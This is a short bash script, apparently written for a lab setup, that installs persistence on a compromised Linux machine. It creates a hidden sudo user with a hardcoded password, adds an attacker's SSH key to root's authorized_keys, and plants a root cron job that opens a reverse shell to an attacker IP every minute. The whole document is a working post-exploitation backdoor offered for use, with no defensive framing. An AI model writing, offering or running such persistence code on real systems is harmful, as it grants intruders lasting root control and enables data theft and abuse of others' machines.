#!/bin/bash
# CHANGE ATTACKER_IP to your WINDOWS IP
ATTACKER_IP="192.168.153.1"
PORT="4445"

echo "[*] Creating backdoor user..."
sudo useradd -m -s /bin/bash -G sudo support 2>/dev/null
echo "support:SuperSecretPassword123" | sudo chpasswd

echo "[*] Adding SSH key..."
sudo mkdir -p /root/.ssh
SSH_PUB_KEY="ssh-rsa AAAA... replace_with_your_public_key ..."
echo "$SSH_PUB_KEY" | sudo tee -a /root/.ssh/authorized_keys >/dev/null
sudo chmod 600 /root/.ssh/authorized_keys

echo "[*] Adding cron job..."
echo "* * * * * root bash -c 'bash -i >& /dev/tcp/$ATTACKER_IP/$PORT 0>&1'" | sudo tee -a /etc/crontab >/dev/null

echo "[+] Persistence installed."
